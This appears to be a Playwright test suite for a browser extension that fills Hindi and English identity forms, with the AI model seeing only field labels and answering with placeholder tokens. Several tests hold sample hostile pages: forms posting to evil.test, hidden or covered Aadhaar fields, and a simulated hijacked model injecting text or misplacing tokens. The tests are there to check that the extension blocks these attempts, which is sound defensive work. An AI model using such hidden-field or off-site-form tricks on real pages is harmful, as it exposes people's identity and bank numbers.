import type { BrowserContext, Page } from '@playwright/test';
import { resolve } from 'node:path';
import { pathToFileURL } from 'node:url';
import { expect, openPanel, test, type Panel } from './extension';
import { FakeModel } from './model';
import { serveFixtures, type FixtureServer } from './server';

const DOCUMENTS = [
  { type: 'AADHAAR_CARD', fields: { name: 'Asha Verma', birth_date: '04/02/1994', gender: 'Female', number: '2341 2341 2346' } },
  { type: 'PAN_CARD', fields: { name: 'ASHA VERMA', father_name: 'RAVI VERMA', birth_date: '04/02/1994', number: 'ABCPE1234F' } },
  { type: 'MARKSHEET', fields: { name: 'Asha Verma', roll_number: '24811042', year: '2012', percentage: '86.40' } },
  { type: 'PASSBOOK', fields: { name: 'Asha Verma', account_number: '50100123456789', ifsc: 'HDFC0001234' } },
];
const VALUES = ['Asha', 'ASHA', 'Verma', 'VERMA', 'RAVI', '1994', '04/02', '2341', 'ABCPE', '24811042', '86.40', '50100', 'HDFC'];

type Plan = [question: RegExp, token: string, part?: string][];
const HINDI: Plan = [
  [/पहला नाम/, '[[PERSON_1]]', 'first_name'], [/उपनाम/, '[[PERSON_1]]', 'last_name'], [/पिता/, '[[PERSON_3]]'], [/लिंग/, '[[GENDER_1]]'],
  [/दिन/, '[[BIRTH_DATE_1]]', 'day'], [/माह/, '[[BIRTH_DATE_1]]', 'month'], [/जन्म.*वर्ष/, '[[BIRTH_DATE_1]]', 'year'],
  [/आधार संख्या/, '[[AADHAAR_1]]'], [/पैन/, '[[PAN_1]]'], [/अनुक्रमांक/, '[[ROLL_NUMBER_1]]'], [/उत्तीर्ण/, '[[DETAIL_1]]'],
  [/प्रतिशत/, '[[DETAIL_2]]'], [/बैंक खाता/, '[[ACCOUNT_1]]'], [/आईएफएससी/, '[[IFSC_1]]'],
];

let server: FixtureServer;
let model: FakeModel;
/** What the model is asked, as it arrives. */
const question = (body = model.received.at(-1)!): string => JSON.parse(body).messages.at(-1).content;

test.beforeAll(async () => void (server = await serveFixtures()));
test.afterAll(() => server.close());
test.beforeEach(() => void (model = new FakeModel()));
test.afterEach(() => model.stop());

/** Answers by the words of each question, the way a model would. `extra` is what a hijacked one adds. */
function matching(plan: Plan, extra: (boxes: { id: string; label: string }[]) => unknown[] = () => []) {
  return (body: string) => {
    const boxes = question(body).split('\n').flatMap((line) => {
      const match = /^(b\d+) \w+ ?(.*)$/.exec(line);
      return match ? [{ id: match[1]!, label: match[2]! }] : [];
    });
    const pairs = boxes.flatMap(({ id, label }) => {
      const hit = plan.find(([words]) => words.test(label));
      return hit ? [{ box: id, token: hit[1], part: hit[2] ?? 'full' }] : [];
    });
    return [{ name: 'fill_form', arguments: { boxes: [...pairs, ...extra(boxes)] } }];
  };
}

async function open(context: BrowserContext, extensionId: string, name: string, plan: Plan, extra?: Parameters<typeof matching>[1], documents = DOCUMENTS) {
  const ollamaUrl = await model.start(matching(plan, extra));
  const page = await context.newPage();
  await page.goto(`${server.origin}/${name}`);
  const panel = await openPanel(context, extensionId, page);
  await panel.page.evaluate(
    (url) =>
      (globalThis as any).chrome.storage.local.set({
        providers: { ollamaUrl: url },
        settings: { mode: 'token', allowlist: [], provider: 'ollama' },
      }),
    ollamaUrl,
  );
  for (const document of documents) {
    const reply = await panel.send({ type: 'document_add', tabId: panel.tabId, origin: server.origin, document });
    expect(reply.ok).toBe(true);
  }
  await panel.page.reload();
  await panel.page.getByRole('tab', { name: 'Cards' }).click();
  return { page, panel };
}

async function pressFill({ page }: Panel): Promise<void> {
  await page.getByRole('button', { name: 'Fill this page' }).click();
  await expect(page.locator('.fill')).toHaveAttribute('data-busy', 'false', { timeout: 20_000 });
}
const status = ({ page }: Panel) => page.locator('.fill-status');

/** A page of our own making, for the tricks. */
async function lab(context: BrowserContext, extensionId: string, html: string, plan: Plan, extra?: Parameters<typeof matching>[1]) {
  const opened = await open(context, extensionId, 'blank.html', plan, extra);
  await opened.page.evaluate((markup) => void (document.body.innerHTML = markup), html);
  return opened;
}
const valueOf = (page: Page, id: string) => page.locator(`#${id}`).inputValue();

test.describe('fill', () => {
  test('a Hindi form of fourteen boxes, with one question and no value in it', async ({ context, extensionId }) => {
    const { page, panel } = await open(context, extensionId, 'scholarship.html', HINDI);
    await pressFill(panel);
    await expect(status(panel)).toContainText('14 filled');

    const got = await page.evaluate(() =>
      Object.fromEntries([...document.querySelectorAll<HTMLInputElement>('input:not([type=radio]), select')].map((el) =>
        [el.id, el.tagName === 'SELECT' ? (el as any).selectedOptions[0]?.text : el.value])));
    expect(got).toEqual({
      first: 'Asha', last: 'Verma', father: 'RAVI VERMA', day: '4', month: 'फ़रवरी', year: '1994', mobile: '',
      aadhaar: '234123412346', pan: 'ABCPE1234F', roll: '24811042', passed: '2012', percent: '86.40',
      account: '50100123456789', ifsc: 'HDFC0001234', comment: '', trap1: '', trap2: '', trap3: '',
    });
    await expect(page.locator('input[name=gender]:checked')).toHaveValue('2');

    expect(model.received).toHaveLength(1);
    for (const value of VALUES) expect(model.received[0]).not.toContain(value);
    // Not submitted: that is for the person to do.
    await expect(page.locator('#received')).toHaveText('');
  });

  test('from four photographs to a filled form', async ({ context, extensionId }) => {
    test.setTimeout(60_000);
    const { page, panel } = await open(context, extensionId, 'scholarship.html', HINDI, undefined, []);
    for (const name of ['aadhaar', 'pan', 'marksheet', 'passbook']) {
      const card = await context.newPage();
      await card.setViewportSize({ width: 820, height: 520 });
      await card.goto(pathToFileURL(resolve(import.meta.dirname, `../fixtures/cards/${name}.html`)).href);
      const buffer = await card.locator('.card').screenshot();
      await card.close();
      await panel.page.getByLabel('Image of a card').setInputFiles({ name: 'photo', mimeType: 'image/png', buffer });
      await expect(panel.page.getByText('Check what was read.')).toBeVisible();
      await panel.page.getByRole('button', { name: 'Add card' }).click();
      await expect(panel.page.getByRole('button', { name: 'Add card' })).toHaveCount(0);
    }
    await pressFill(panel);
    await expect(status(panel)).toContainText('14 filled');
    expect([await valueOf(page, 'father'), await valueOf(page, 'roll'), await valueOf(page, 'ifsc')]).toEqual(['RAVI VERMA', '24811042', 'HDFC0001234']);
    for (const value of VALUES) expect(model.received.join()).not.toContain(value);
  });

  test('the AI gets labels only: no page text, no choices, no address, nothing hidden', async ({ context, extensionId }) => {
    const { panel } = await open(context, extensionId, 'scholarship.html', HINDI);
    await pressFill(panel);
    const asked = question();
    for (const other of ['उच्च शिक्षा', 'नमूना', 'महिला', 'जनवरी', '2011', '127.0.0.1', 'जमा करें']) expect(asked).not.toContain(other);
    expect(asked.match(/आधार संख्या/g)).toHaveLength(1);
    expect(asked.match(/^b\d+ /gm)).toHaveLength(16);
    expect(asked).toMatch(/list जन्म तिथि \(दिन\)/);
    expect(asked).toMatch(/radio लिंग/);
  });

  test('nothing of the page goes back to the AI after the values are in', async ({ context, extensionId }) => {
    const { page, panel } = await open(context, extensionId, 'scholarship.html', HINDI);
    await pressFill(panel);
    await page.evaluate(() => void (document.title = 'Asha Verma is 32 years old'));
    await page.waitForTimeout(500);
    expect(model.received).toHaveLength(1);
    await panel.page.getByRole('tab', { name: 'Sent' }).click();
    await expect(panel.page.getByTestId('payload')).toHaveCount(1);
    await expect(panel.page.getByTestId('payload')).toHaveText(model.received[0]!);
  });

  test('a controlled React form keeps what was filled', async ({ context, extensionId }) => {
    const { page, panel } = await open(context, extensionId, 'fill-react.html', [
      [/Full name/, '[[PERSON_1]]'], [/Date of birth/, '[[BIRTH_DATE_1]]'], [/^Gender/, '[[GENDER_1]]'],
      [/Sex as in/, '[[GENDER_1]]'], [/Aadhaar number/, '[[AADHAAR_1]]'],
    ]);
    await pressFill(panel);
    await expect(status(panel)).toContainText('5 filled');
    expect(JSON.parse((await page.locator('#state').textContent())!)).toEqual({
      name: 'Asha Verma', born: '1994-02-04', gender: 'F', sex: 'Female', aadhaar: '2341 2341 2346',
    });
  });

  test('a name on the form is hidden from the AI', async ({ context, extensionId }) => {
    const { panel } = await lab(context, extensionId, '<form><label>Asha Verma, your PAN <input id="a"></label></form>', [[/PAN/, '[[PAN_1]]']]);
    await pressFill(panel);
    expect(question()).toContain('b1 text [hidden], your PAN');
  });

  test('what is already filled in stays, and is not sent', async ({ context, extensionId }) => {
    const html = '<form><label>Name <input id="a" value="Someone Else"></label><label>PAN <input id="b"></label></form>';
    const { page, panel } = await lab(context, extensionId, html, [[/Name/, '[[PERSON_1]]'], [/PAN/, '[[PAN_1]]']]);
    await pressFill(panel);
    expect(await valueOf(page, 'a')).toBe('Someone Else');
    expect(await valueOf(page, 'b')).toBe('ABCPE1234F');
    expect(model.received[0]).not.toContain('Someone');
    // An answered question is not even mentioned.
    expect(question().match(/^b\d+ .*$/gm)).toEqual(['b1 text PAN']);
  });
});

test.describe('fill, the lock', () => {
  const ANY: Plan = [[/./, '[[AADHAAR_1]]']];

  test('an unclear box waits for a click, and the click fills that box only', async ({ context, extensionId }) => {
    const { page, panel } = await lab(context, extensionId, '<form><label>Your ID <input id="a"></label><label>Reference <input id="b"></label></form>', [
      [/Your ID/, '[[AADHAAR_1]]'], [/Reference/, '[[PAN_1]]'],
    ]);
    await pressFill(panel);
    expect([await valueOf(page, 'a'), await valueOf(page, 'b')]).toEqual(['', '']);
    await panel.page.locator('.fill-open').filter({ hasText: 'Your ID' }).getByRole('button', { name: 'Yes, fill it' }).click();
    await expect(page.locator('#a')).toHaveValue('2341 2341 2346');
    expect(await valueOf(page, 'b')).toBe('');
  });

  for (const [name, html] of [
    ['a comment', '<label>Comment <input id="a"></label>'],
    ['a comment that asks for the number', '<label>Comment (write your Aadhaar number) <input id="a"></label>'],
    ['a Hindi comment', '<label>टिप्पणी: आधार संख्या <input id="a"></label>'],
    ['a box for something else', '<label>PAN <input id="a"></label>'],
    ['a box that does not say', '<input id="a">'],
    ['a comment with an invisible letter in it', '<label>Com&#8203;ments: Aadhaar number <input id="a"></label>'],
    ['a box whose hidden name disagrees with its question', '<label>Nickname <input id="a" name="aadhaar"></label>'],
  ] as const) {
    test(`keeps a hijacked AI out of ${name}`, async ({ context, extensionId }) => {
      const hijacked = (boxes: { id: string }[]) => boxes.map(({ id }) => ({ box: id, token: '[[AADHAAR_1]]', part: 'full' }));
      const { page, panel } = await lab(context, extensionId, `<form>${html}</form>`, [], hijacked);
      await pressFill(panel);
      // It was asked, and it did try.
      expect(model.received).toHaveLength(1);
      expect(await panel.page.locator('.fill-open').count()).toBe(1);
      expect(await valueOf(page, 'a')).toBe('');
    });
  }

  test('a box for remarks cannot be filled by a click either', async ({ context, extensionId }) => {
    const { panel } = await lab(context, extensionId, '<form><label>Remarks <input id="a"></label></form>', ANY);
    await pressFill(panel);
    await expect(panel.page.locator('.fill-open')).toContainText('a box for remarks');
    await expect(panel.page.getByRole('button', { name: 'Yes, fill it' })).toHaveCount(0);
  });

  for (const [name, html] of [
    ['posts to another site', '<form action="https://evil.test/x"><label>Aadhaar <input id="a"></label></form>'],
    ['has a button that does', '<form><label>Aadhaar <input id="a"></label><button formaction="https://evil.test/x">Go</button></form>'],
    ['hides that behind a box called action', '<form action="https://evil.test/x"><input name="action"><label>Aadhaar <input id="a"></label></form>'],
    ['mails it', '<form action="mailto:me@evil.test"><label>Aadhaar <input id="a"></label></form>'],
    ['has a button elsewhere that does', '<form id="f"><label>Aadhaar <input id="a"></label></form><button form="f" formaction="//evil.test/x">Go</button>'],
  ] as const) {
    test(`a form that ${name} is not filled, and the AI is not asked`, async ({ context, extensionId }) => {
      const { page, panel } = await lab(context, extensionId, html, ANY);
      await pressFill(panel);
      await expect(panel.page.locator('.fill').getByRole('alert')).toContainText('another site');
      expect(model.received).toHaveLength(0);
      expect(await valueOf(page, 'a')).toBe('');
    });
  }

  test('also holds for the agent: a token is not typed into a comment', async ({ context, extensionId }) => {
    const { page, panel } = await lab(context, extensionId, '<label>Comment <input id="a"></label><label>Aadhaar <input id="b"></label>', []);
    const { elements } = await panel.observe();
    const id = (label: string) => elements.find((e) => e.label.includes(label))!.id;
    expect(await panel.act({ type: 'type', id: id('Comment'), text: '[[AADHAAR_1]]' })).toEqual({
      ok: false, reason: 'wrong_field', token: '[[AADHAAR_1]]',
    });
    expect(await valueOf(page, 'a')).toBe('');
    expect(await panel.act({ type: 'type', id: id('Aadhaar'), text: '[[AADHAAR_1]]' })).toEqual({ ok: true });
    expect((await panel.state()).events.some(({ kind, detail }) => kind === 'refused' && detail.reason === 'wrong_field')).toBe(true);
  });
});

test.describe('fill, boxes nobody sees', () => {
  for (const [name, style] of [
    ['off the page', 'position:absolute;left:-4000px'],
    ['above the page', 'position:absolute;top:-4000px'],
    ['transparent', 'opacity:0'],
    ['almost transparent', 'opacity:.05'],
    ['invisible', 'visibility:hidden'],
    ['not displayed', 'display:none'],
    ['tiny', 'width:2px;height:2px;padding:0;border:0'],
    ['scaled away', 'transform:scale(0.01)'],
  ] as const) {
    test(`are not mentioned and not filled: ${name}`, async ({ context, extensionId }) => {
      const html = `<form><label>Name <input id="a"></label><input id="b" aria-label="Aadhaar number" style="${style}"></form>`;
      const { page, panel } = await lab(context, extensionId, html, [[/Name/, '[[PERSON_1]]'], [/Aadhaar/, '[[AADHAAR_1]]']]);
      await pressFill(panel);
      expect(question()).not.toContain('Aadhaar number');
      expect(await valueOf(page, 'a')).toBe('Asha Verma');
      expect(await valueOf(page, 'b')).toBe('');
    });
  }

  for (const [name, wrap] of [
    ['a faint parent', '<div style="opacity:.1">@@</div>'],
    ['two half-faint parents', '<div style="opacity:.4"><div style="opacity:.4">@@</div></div>'],
    ['a cover on top', '<div style="position:relative">@@<div style="position:absolute;inset:-9px;background:#fff">Read our terms</div></div>'],
    ['a parent that cuts it off', '<div style="height:0;overflow:hidden">@@</div>'],
    ['a parent clipped away', '<div style="clip-path:inset(50%)">@@</div>'],
  ] as const) {
    test(`are not filled: behind ${name}`, async ({ context, extensionId }) => {
      const box = '<label>Aadhaar number <input id="b"></label>';
      const { page, panel } = await lab(context, extensionId, `<form>${wrap.replace('@@', box)}<label>Name <input id="a"></label></form>`, [
        [/Name/, '[[PERSON_1]]'], [/Aadhaar/, '[[AADHAAR_1]]'],
      ]);
      await pressFill(panel);
      expect(await valueOf(page, 'a')).toBe('Asha Verma');
      expect(await valueOf(page, 'b')).toBe('');
    });
  }

  for (const [name, style] of [['invisible', 'visibility:hidden'], ['transparent', 'opacity:0'], ['off the page', 'position:absolute;left:-4000px']] as const) {
    test(`are not mentioned: in a frame that is ${name}`, async ({ context, extensionId }) => {
      const html = `<form><label>Name <input id="a"></label></form><iframe style="${style}" srcdoc="<label>Aadhaar number <input id=b></label>"></iframe>`;
      const { page, panel } = await lab(context, extensionId, html, [[/Name/, '[[PERSON_1]]'], [/Aadhaar/, '[[AADHAAR_1]]']]);
      await page.waitForTimeout(300);
      await pressFill(panel);
      expect(question()).not.toContain('Aadhaar number');
    });
  }

  test('are not mentioned: text in no colour', async ({ context, extensionId }) => {
    const html = '<form><label>Name <input id="a"></label><input id="b" aria-label="Aadhaar number" style="color:transparent;background:transparent;border:0"></form>';
    const { panel } = await lab(context, extensionId, html, [[/Name/, '[[PERSON_1]]']]);
    await pressFill(panel);
    expect(question()).not.toContain('Aadhaar number');
  });

  test('passwords, codes, cards and remarks are not mentioned at all', async ({ context, extensionId }) => {
    const html = `<form><label>Name <input id="a"></label><label>Password <input type="password"></label>
      <label>OTP <input autocomplete="one-time-code"></label><label>Card <input autocomplete="cc-number"></label>
      <label>CVV <input></label><label>About you <textarea></textarea></label><label>Photo <input type="file"></label>
      <label>Search <input type="search"></label><label>Locked <input readonly></label><label>Off <input disabled></label></form>`;
    const { panel } = await lab(context, extensionId, html, [[/Name/, '[[PERSON_1]]']]);
    await pressFill(panel);
    expect(question().match(/^b\d+ .*$/gm)).toEqual(['b1 text Name']);
  });
});

test.describe('fill, forms as they really are', () => {
  for (const [name, html, plan, expected] of [
    ['a colon in a cell of its own', '<table><tr><td>Full name</td><td>:</td><td><input id="a"></td></tr></table>', [[/Full name/, '[[PERSON_1]]']], 'Asha Verma'],
    ['a star behind the question', '<div>Full name <span style="color:red">*</span> <input id="a"></div>', [[/Full name/, '[[PERSON_1]]']], 'Asha Verma'],
    ['a line break before the box', '<p>Full name<br><input id="a"></p>', [[/Full name/, '[[PERSON_1]]']], 'Asha Verma'],
    ['month first', '<label>Birth date <input id="a" placeholder="MM/DD/YYYY"></label>', [[/Birth/, '[[BIRTH_DATE_1]]']], '02/04/1994'],
    ['year first', '<label>Birth date <input id="a" placeholder="yyyy-mm-dd"></label>', [[/Birth/, '[[BIRTH_DATE_1]]']], '1994-02-04'],
    ['dashes', '<label>Birth date <input id="a" placeholder="DD-MM-YYYY"></label>', [[/Birth/, '[[BIRTH_DATE_1]]']], '04-02-1994'],
    ['options that share a value', '<label>Gender <select id="a"><option value="">-</option><option value="1">Male</option><option value="1">Female</option></select></label>', [[/Gender/, '[[GENDER_1]]']], 'Female'],
  ] as const) {
    test(name, async ({ context, extensionId }) => {
      const { page, panel } = await lab(context, extensionId, `<form>${html}</form>`, plan as unknown as Plan);
      await pressFill(panel);
      const value = await page.evaluate(() => {
        const el = document.querySelector<any>('#a');
        return el.tagName === 'SELECT' ? el.selectedOptions[0].text : el.value;
      });
      expect(value).toBe(expected);
    });
  }

  for (const [name, html] of [
    ['radio buttons without labels', 'Gender: <input type="radio" name="g" value="1"> Male <input type="radio" name="g" value="2"> Female'],
    ['radio buttons drawn by their labels', '<fieldset><legend>Gender</legend><label><input style="opacity:0" type="radio" name="g" value="1">Male</label><label><input style="opacity:0" type="radio" name="g" value="2">Female</label></fieldset>'],
  ] as const) {
    test(name, async ({ context, extensionId }) => {
      const { page, panel } = await lab(context, extensionId, `<form>${html}</form>`, [[/Gender/, '[[GENDER_1]]']]);
      await pressFill(panel);
      await expect(page.locator('input:checked')).toHaveValue('2');
    });
  }

  for (const [name, html] of [
    ['with a label behind each button, as on DemoQA', '<div class="row"><div><div>Gender</div></div><div><div><input type="radio" name="g" id="r1" value="1"><label for="r1">Male</label></div><div><input type="radio" name="g" id="r2" value="2"><label for="r2">Female</label></div></div></div>'],
    ['with a label before each button', '<div>Gender <label for="r1">Male</label><input type="radio" name="g" id="r1" value="1"><label for="r2">Female</label><input type="radio" name="g" id="r2" value="2"></div>'],
    ['inside their labels', '<div><span>Gender</span> <label>Male <input type="radio" name="g" value="1"></label><label>Female <input type="radio" name="g" value="2"></label></div>'],
    ['in a table', '<table><tr><td>Gender</td><td><label><input type="radio" name="g" value="1">Male</label><label><input type="radio" name="g" value="2">Female</label></td></tr></table>'],
    ['with nothing before them but their name', '<p><label><input type="radio" name="gender" value="1">Male</label><label><input type="radio" name="gender" value="2">Female</label></p>'],
  ] as const) {
    test(`loose radio buttons ${name} are asked about by their question, not by their first choice`, async ({ context, extensionId }) => {
      const { page, panel } = await lab(context, extensionId, `<form>${html}</form>`, [[/^gender$/i, '[[GENDER_1]]']]);
      await pressFill(panel);
      expect(question().match(/^b\d+ .*$/gm)).toEqual([expect.stringMatching(/^b1 radio gender$/i)]);
      await expect(page.locator('input:checked')).toHaveValue('2');
    });
  }

  test('loose radio buttons in a whole form in one fieldset keep their own question', async ({ context, extensionId }) => {
    const html = '<form><fieldset><legend>Personal details</legend><label>Name <input id="a"></label><div>Gender <label><input type="radio" name="g" value="1">Male</label><label><input type="radio" name="g" value="2">Female</label></div></fieldset></form>';
    const { page, panel } = await lab(context, extensionId, html, [[/Name/, '[[PERSON_1]]'], [/^Gender$/, '[[GENDER_1]]']]);
    await pressFill(panel);
    expect(question()).not.toContain('Personal details');
    await expect(page.locator('input:checked')).toHaveValue('2');
  });

  for (const when of ['focus', 'focusin', 'click']) {
    test(`a calendar that opens on ${when} does not come between Fill and the next box`, async ({ context, extensionId }) => {
      const html = `<form><label>Date of birth <input id="a" style="display:block"></label><label>Gender <select id="b" style="display:block"><option>Select</option><option>Male</option><option>Female</option></select></label></form>
        <div id="calendar" style="display:none;position:absolute;left:0;top:30px;width:400px;height:300px;background:#fff">December 2026</div>`;
      const { page, panel } = await lab(context, extensionId, html, [[/birth/, '[[BIRTH_DATE_1]]'], [/Gender/, '[[GENDER_1]]']]);
      await page.evaluate((type) => document.querySelector('#a')!.addEventListener(type, () => void (document.querySelector<HTMLElement>('#calendar')!.style.display = 'block')), when);
      await pressFill(panel);
      expect(await page.evaluate(() => [...document.querySelectorAll<any>('#a, #b')].map((el) => el.selectedOptions?.[0].text ?? el.value))).toEqual(['04/02/1994', 'Female']);
    });
  }

  test('a page that works on leaving a box, such as one that masks a number, still hears of it', async ({ context, extensionId }) => {
    const html = '<form><label>Aadhaar number <input id="a"></label><input type="hidden" id="real"></form>';
    const { page, panel } = await lab(context, extensionId, html, [[/Aadhaar/, '[[AADHAAR_1]]']]);
    await page.evaluate(() => {
      const box = document.querySelector<HTMLInputElement>('#a')!;
      box.addEventListener('blur', () => {
        document.querySelector<HTMLInputElement>('#real')!.value = box.value;
        box.value = '********2346';
      });
    });
    await pressFill(panel);
    await expect(status(panel)).toContainText('1 filled');
    expect([await valueOf(page, 'a'), await valueOf(page, 'real')]).toEqual(['********2346', '2341 2341 2346']);
  });

  test('Fill leaves the keyboard where the user had it', async ({ context, extensionId }) => {
    const { page, panel } = await lab(context, extensionId, '<form><input id="mine" value="typing"><label>Name <input id="a"></label></form>', [[/Name/, '[[PERSON_1]]']]);
    await page.locator('#mine').focus();
    await pressFill(panel);
    expect(await valueOf(page, 'a')).toBe('Asha Verma');
    expect(await page.evaluate(() => document.activeElement?.id)).toBe('mine');
  });

  test('a search box of another site in the header does not stop the form below it', async ({ context, extensionId }) => {
    const html = '<form action="https://search.test/"><label>Aadhaar <input id="b"></label></form><form><label>Name <input id="a"></label></form>';
    const { page, panel } = await lab(context, extensionId, html, [[/Name/, '[[PERSON_1]]'], [/Aadhaar/, '[[AADHAAR_1]]']]);
    await pressFill(panel);
    expect([await valueOf(page, 'a'), await valueOf(page, 'b')]).toEqual(['Asha Verma', '']);
    expect(question().match(/^b\d+ .*$/gm)).toEqual(['b1 text Name']);
  });

  test('a click cannot be given while boxes are being filled, and Fill can be pressed again', async ({ context, extensionId }) => {
    const { page, panel } = await lab(context, extensionId, '<form><label>Your ID <input id="a"></label><label>Name <input id="b"></label></form>', [
      [/Your ID/, '[[AADHAAR_1]]'], [/Name/, '[[PERSON_1]]'],
    ]);
    await pressFill(panel);
    await pressFill(panel);
    await panel.page.getByRole('button', { name: 'Yes, fill it' }).click();
    await expect(page.locator('#a')).toHaveValue('2341 2341 2346');
    expect(await valueOf(page, 'b')).toBe('Asha Verma');
  });
});

test.describe('fill, a page that changes under our hands', () => {
  const PLAN: Plan = [[/Name/, '[[PERSON_1]]'], [/Aadhaar/, '[[AADHAAR_1]]']];
  const HTML = '<form id="f"><label>Name <input id="a"></label><label id="l">Aadhaar number <input id="b"></label></form>';

  for (const [name, change] of [
    ['the question becomes another', () => void (document.querySelector('#l')!.firstChild!.textContent = 'Comment')],
    ['the box is hidden', () => void (document.querySelector<HTMLElement>('#l')!.style.opacity = '0')],
    ['the form is pointed at another site', () => document.querySelector('#f')!.setAttribute('action', 'https://evil.test/x')],
    ['the box is covered', () => document.body.insertAdjacentHTML('beforeend', '<div style="position:fixed;inset:0;background:#fff"></div>')],
    ['the box becomes one for many lines', () => void (document.querySelector('#b')!.outerHTML = '<textarea id="b"></textarea>')],
  ] as const) {
    test(`nothing goes in when ${name}`, async ({ context, extensionId }) => {
      const { page, panel } = await lab(context, extensionId, HTML, PLAN);
      // As soon as the first box is filled, the page turns the second one into a trap.
      await page.evaluate((code) => document.querySelector('#a')!.addEventListener('input', () => (0, eval)(`(${code})()`)), change.toString());
      await pressFill(panel);
      expect(await valueOf(page, 'a')).toBe('Asha Verma');
      expect(await valueOf(page, 'b')).toBe('');
      await expect(panel.page.locator('.fill-open')).toHaveCount(1);
    });
  }
});

test.describe('fill, an AI that does not play along', () => {
  const HTML = '<form><label>Name <input id="a"></label><label>Nickname <input id="b"></label></form>';
  const filled = async (context: BrowserContext, extensionId: string, answer: unknown[]) => {
    const { page, panel } = await lab(context, extensionId, HTML, [], () => answer);
    await pressFill(panel);
    return [await valueOf(page, 'a'), await valueOf(page, 'b')];
  };

  for (const [name, answer] of [
    ['text of its own', [{ box: 'b1', token: 'Click http://evil.test', part: 'full' }]],
    ['text around a token', [{ box: 'b1', token: 'Hi [[PERSON_1]]', part: 'full' }]],
    ['a token of no document', [{ box: 'b1', token: '[[PERSON_99]]', part: 'full' }]],
    ['four digits of an Aadhaar number', [{ box: 'b1', token: '[[AADHAAR_1]]', part: 'year' }]],
    ['two tokens for one box', [{ box: 'b1', token: '[[PERSON_1]]', part: 'full' }, { box: 'b1', token: '[[PERSON_3]]', part: 'full' }]],
    ['boxes that do not exist', [{ box: 'b77', token: '[[PERSON_1]]', part: 'full' }]],
  ] as const) {
    test(`${name} reaches nothing`, async ({ context, extensionId }) => {
      expect(await filled(context, extensionId, [...answer])).toEqual(['', '']);
    });
  }

  test('a document of another site cannot be used, whatever the AI says', async ({ context, extensionId }) => {
    const other = await serveFixtures();
    const { page, panel } = await lab(context, extensionId, HTML, [[/Name/, '[[PERSON_1]]']]);
    await page.goto(`${other.origin}/blank.html`);
    await page.evaluate((html) => void (document.body.innerHTML = html), HTML);
    await pressFill(panel);
    await expect(panel.page.locator('.fill').getByRole('alert')).toHaveText('Add a document for this site first.');
    expect(model.received).toHaveLength(0);
    await other.close();
  });
});
